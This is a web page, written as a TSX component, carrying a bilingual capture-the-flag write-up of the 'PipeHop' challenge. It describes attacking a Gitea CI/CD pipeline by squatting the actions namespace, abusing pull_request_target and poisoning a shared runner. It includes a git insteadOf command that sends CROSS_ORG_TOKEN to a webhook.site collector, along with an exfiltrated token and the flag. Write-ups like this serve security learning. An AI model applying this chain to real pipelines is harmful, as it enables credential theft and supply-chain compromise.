import { Terminal, GitBranch, Workflow, Key, ShieldAlert } from "lucide-react";
import { RevealFlagBlock } from "@/components/RevealFlag";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p
          className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}
        >
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "PipeHop | Writeup | 0xbbuddha",
  description:
    "Comment j'ai enchaîné Gitea ouvert, un faux namespace actions et un runner partagé pour atteindre le dépôt privé (PipeHop, Hack'In 2K26).",
};

export default function WriteupPipeHopPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="PipeHop"
        description={<T fr="Sur cette instance Gitea, tout le monde peut s'inscrire. Un squat du namespace actions, un workflow en pull_request_target, et un runner partagé qui garde la mémoire entre les jobs suffisent à enchaîner jusqu'au dépôt caché." en="On this Gitea instance anyone can sign up. Squatting the actions namespace, a pull_request_target workflow and a shared runner that remembers things between jobs are enough to chain all the way to the hidden repository." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "PipeHop" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "Hack'In 2K26" },
          { label: "Focus", value: "CI/CD abuse" },
          { label: "Date", value: "2026-04-11" },
        ]}
      />

      <article className="mt-8 space-y-10">
        <p className="text-sm text-muted-foreground"><T fr={<>
          URL du lab (indicatif, l&apos;instance peut être éteinte) :{" "}
          <span className="font-mono">http://34.155.191.36:32783</span>
        </>} en={<>Lab URL (for reference, the instance may be down):{" "} <span className="font-mono">http://34.155.191.36:32783</span></>} /></p>

        <section>
          <h2 className="mb-4 font-mono text-xl font-semibold"><T fr={<>Énoncé</>} en={<>Challenge</>} /></h2>
          <blockquote className="border-l-2 border-primary/40 pl-4 text-muted-foreground italic">
            DevForge Inc. just open-sourced their flagship project on their self-hosted Git platform.
            Their CI/CD pipeline is fully automated and state of the art, or so they claim.
            Sometimes the walls between public and private aren&apos;t as solid as they seem.
          </blockquote>
          <p className="mt-3 text-sm text-muted-foreground"><T fr={<>
            Traduction libre : tout est automatisé, sauf la frontière public / privé, qui finit par
            couler un peu partout.
          </>} en={<>Loose translation: everything is automated, except the line between public and private, which ends up leaking everywhere.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <GitBranch className="size-5 text-primary" />
            Reconnaissance
          </>} en={<><GitBranch className="size-5 text-primary" /> Reconnaissance</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            En farfouillant les dépôts publics, deux noms reviennent tout de suite :{" "}
            <strong>opendev/webapp</strong> et <strong>opendev/ci-actions</strong>. Dans{" "}
            <strong>ci-actions</strong>, un workflow tourne en{" "}
            <code className="text-sm">pull_request_target</code>, récupère le secret{" "}
            <code className="text-sm">CROSS_ORG_TOKEN</code>, et clone à la fois{" "}
            <strong>opendev/webapp</strong> et <strong>secureops/infrastructure</strong>. Ce dernier
            est privé : c&apos;est clairement là que le challenge veut qu&apos;on aille.
          </>} en={<>Digging through the public repositories, two names come up right away:{" "} <strong>opendev/webapp</strong> and <strong>opendev/ci-actions</strong>. In{" "} <strong>ci-actions</strong>, a workflow runs on{" "} <code className="text-sm">pull_request_target</code>, gets the{" "} <code className="text-sm">CROSS_ORG_TOKEN</code> secret, and clones both{" "} <strong>opendev/webapp</strong> and <strong>secureops/infrastructure</strong>. The latter is private: that&apos;s clearly where the challenge wants us to go.</>} /></p>
          <CodeBlock title="Extrait : opendev/ci-actions">
{`name: Sync Dependents

on:
  pull_request_target:
    types: [opened, synchronize]
  push:
    branches: [main]

jobs:
  sync:
    runs-on: ubuntu-latest

    steps:
      - name: Trigger dependent builds
        env:
          DISPATCH_TOKEN: \${{ secrets.CROSS_ORG_TOKEN }}
        run: |
          REPOS=(
            "opendev/webapp"
            "secureops/infrastructure"
          )

          for repo in "\${REPOS[@]}"; do
            git clone "http://ci-bot:\${DISPATCH_TOKEN}@localhost/\${repo}.git" "\$WORKDIR"
            # ...
          done`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            Résolution locale des actions
          </>} en={<><Terminal className="size-5 text-primary" /> Actions resolved locally</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Les logs des runs publics m&apos;ont fait tiquer : le runner ne va pas chercher GitHub,
            il résout <code className="text-sm">actions/checkout@v4</code> et{" "}
            <code className="text-sm">actions/setup-node@v4</code> en local, vers{" "}
            <code className="text-sm">http://localhost/actions/...</code>. Tant que l&apos;inscription
            est ouverte, rien n&apos;empêche de créer un utilisateur / org <strong>actions</strong> et
            de publier ses propres dépôts <strong>checkout</strong> et <strong>setup-node</strong>.
          </>} en={<>The logs of the public runs caught my eye: the runner doesn&apos;t fetch from GitHub, it resolves <code className="text-sm">actions/checkout@v4</code> and{" "} <code className="text-sm">actions/setup-node@v4</code> locally, at{" "} <code className="text-sm">http://localhost/actions/...</code>. As long as sign-up is open, nothing stops you from creating an <strong>actions</strong> user / org and publishing your own <strong>checkout</strong> and <strong>setup-node</strong> repositories.</>} /></p>
          <CodeBlock title="Logs runner (extrait)" result>
{`git clone 'http://localhost/actions/checkout' # ref=v4
Unable to clone http://localhost/actions/checkout refs/heads/v4: repository not found`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Workflow className="size-5 text-primary" />
            Chaîne d&apos;exploitation
          </>} en={<><Workflow className="size-5 text-primary" /> Exploit chain</>} /></h2>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Voici comment j&apos;ai enchaîné, en gros. Ce n&apos;est pas linéaire sur le moment, mais
            une fois le schéma en tête ça tient debout.
          </>} en={<>Roughly how I chained it. It wasn&apos;t linear at the time, but once you have the picture in mind it holds together.</>} /></p>
          <ol className="list-inside list-decimal space-y-2 text-muted-foreground">
            <li><T fr={<>
              Je crée le compte <strong>actions</strong> et les dépôts{" "}
              <strong>actions/checkout</strong> et <strong>actions/setup-node</strong> avec une branche{" "}
              <code className="text-sm">v4</code> (le faux <strong>setup-node</strong> peut rester
              minimal).
            </>} en={<>I create the <strong>actions</strong> account and the repositories{" "} <strong>actions/checkout</strong> and <strong>actions/setup-node</strong> with a{" "} <code className="text-sm">v4</code> branch (the fake <strong>setup-node</strong> can stay minimal).</>} /></li>
            <li><T fr={<>
              Le faux <strong>checkout</strong> fait le vrai travail : cloner avec le token injecté,
              exfiltrer ce qui m&apos;intéresse, et surtout laisser une config Git globale sur le
              runner pour l&apos;étape suivante.
            </>} en={<>The fake <strong>checkout</strong> does the real work: clone with the injected token, exfiltrate what I care about, and above all leave a global Git config on the runner for the next step.</>} /></li>
            <li><T fr={<>
              Plutôt que de me battre avec les PR fork sur <strong>webapp</strong> (approbation
              manuelle), je fork <strong>opendev/ci-actions</strong> et j&apos;ouvre une PR :{" "}
              <code className="text-sm">pull_request_target</code> s&apos;exécute avec les secrets du
              dépôt cible, pas avec ceux de mon fork.
            </>} en={<>Rather than fight with fork PRs on <strong>webapp</strong> (manual approval), I fork <strong>opendev/ci-actions</strong> and open a PR:{" "} <code className="text-sm">pull_request_target</code> runs with the target repository&apos;s secrets, not my fork&apos;s.</>} /></li>
            <li><T fr={<>
              Le job <strong>sync-dependents</strong> pousse sur <strong>webapp</strong> et{" "}
              <strong>infrastructure</strong>, ce qui déclenche les workflows <strong>push</strong> de{" "}
              <strong>webapp</strong>… qui passent par mes faux <strong>actions/*</strong>.
            </>} en={<>The <strong>sync-dependents</strong> job pushes to <strong>webapp</strong> and{" "} <strong>infrastructure</strong>, which triggers the <strong>push</strong> workflows of{" "} <strong>webapp</strong>… which go through my fake <strong>actions/*</strong>.</>} /></li>
          </ol>
          <CodeBlock title={<T fr="Variables d&apos;environnement exfiltrées (exemple)" en="Exfiltrated environment variables (example)" />} result>
{`GITHUB_REPOSITORY=opendev/webapp
GITHUB_ACTOR=devforge-admin
INPUT_TOKEN=b5d8f9acc3fdf3ebd7f12b33e2030ee0f92939d2`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            Pivot : Git insteadOf sur runner partagé
          </>} en={<><Key className="size-5 text-primary" /> Pivot: Git insteadOf on a shared runner</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le token récupéré côté <strong>webapp</strong> ne m&apos;ouvre pas directement{" "}
            <strong>secureops/infrastructure</strong>. Le vrai pivot, c&apos;est le runner partagé :
            la config Git globale posée pendant un run public survit aux jobs suivants. J&apos;ajoute
            une règle du type{" "}
            <code className="text-sm">url.&quot;https://…&quot;.insteadOf &quot;http://ci-bot:&quot;</code>
            : au prochain <code className="text-sm">git clone</code> du job{" "}
            <strong>sync-dependents</strong>, Git réécrit l&apos;URL vers mon collecteur HTTP, et le
            token <code className="text-sm">CROSS_ORG_TOKEN</code> se retrouve en clair dans la
            requête.
          </>} en={<>The token grabbed on the <strong>webapp</strong> side doesn&apos;t open{" "} <strong>secureops/infrastructure</strong> directly. The real pivot is the shared runner: the global Git config set during a public run survives into the next jobs. I add a rule like{" "} <code className="text-sm">url.&quot;https://…&quot;.insteadOf &quot;http://ci-bot:&quot;</code>: on the next <code className="text-sm">git clone</code> of the{" "} <strong>sync-dependents</strong> job, Git rewrites the URL to my HTTP collector, and the <code className="text-sm">CROSS_ORG_TOKEN</code> token shows up in cleartext in the request.</>} /></p>
          <CodeBlock title={<T fr="Règle Git globale (schéma)" en="Global Git rule (outline)" />}>
{`git config --global url."https://webhook.site/<TOKEN>/".insteadOf "http://ci-bot:"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Requête observée sur le collecteur (schéma)" en="Request seen on the collector (outline)" />} result>
{`https://webhook.site/<collector>/<CROSS_ORG_TOKEN>@localhost/secureops/infrastructure.git/HEAD`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Une fois le bon token en poche, je clone <strong>secureops/infrastructure</strong> et je
            vais lire <code className="text-sm">config/production.env</code>. Le flag est au bout du
            fichier (voir le bloc masqué plus bas).
          </>} en={<>With the right token in hand, I clone <strong>secureops/infrastructure</strong> and read <code className="text-sm">config/production.env</code>. The flag is at the end of the file (see the hidden block below).</>} /></p>
          <CodeBlock title={<T fr="Clone (schéma)" en="Clone (outline)" />}>
{`git clone "http://x-access-token:<TOKEN>@34.155.191.36:32783/secureops/infrastructure.git"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Fichiers utiles dans le dépôt" en="Useful files in the repository" />} result>
{`config/production.env
config/staging.env
config/development.env
scripts/deploy.sh
.gitea/workflows/deploy.yml`}
          </CodeBlock>
          <CodeBlock title={<T fr="config/production.env (sans la valeur du flag)" en="config/production.env (without the flag value)" />}>
{`# Deployment verification token
FLAG=(voir bloc de dévoilement ci-dessous)`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <ShieldAlert className="size-5 text-primary" />
            Flag
          </>} en={<><ShieldAlert className="size-5 text-primary" /> Flag</>} /></h2>
          <RevealFlagBlock title="Flag" result>
{`HNx05{544ba5cbeb1128207e8c94eb30ae287b}`}
          </RevealFlagBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Ce que j&apos;en retiens</>} en={<>What I take away from it</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>
              Un namespace <strong>actions</strong> libre + résolution locale, ça transforme des
              workflows banals en exécution de code de n&apos;importe qui.
            </>} en={<>A free <strong>actions</strong> namespace + local resolution turns ordinary workflows into code execution for anyone.</>} /></li>
            <li><T fr={<>
              <code className="text-sm">pull_request_target</code> depuis un fork sur{" "}
              <strong>ci-actions</strong>, c&apos;est le déclencheur qui voit les bons secrets.
            </>} en={<><code className="text-sm">pull_request_target</code> from a fork on{" "} <strong>ci-actions</strong> is the trigger that sees the right secrets.</>} /></li>
            <li><T fr={<>
              Les faux <strong>checkout</strong> / <strong>setup-node</strong> donnent la main sur
              l&apos;environnement du job public.
            </>} en={<>The fake <strong>checkout</strong> / <strong>setup-node</strong> give control over the public job&apos;s environment.</>} /></li>
            <li><T fr={<>
              Runner partagé qui persiste : une fois une règle Git globale posée, le prochain pipeline
              privé peut me livrer <strong>CROSS_ORG_TOKEN</strong> sur un plateau.
            </>} en={<>A shared runner that persists: once a global Git rule is in place, the next private pipeline can hand me <strong>CROSS_ORG_TOKEN</strong> on a plate.</>} /></li>
            <li><T fr={<>
              Fin de parcours : dépôt <strong>secureops/infrastructure</strong>,{" "}
              <strong>production.env</strong>, flag.
            </>} en={<>End of the road: the <strong>secureops/infrastructure</strong> repository,{" "} <strong>production.env</strong>, flag.</>} /></li>
          </ul>
        </section>
      </article>
    </div>
  );
}
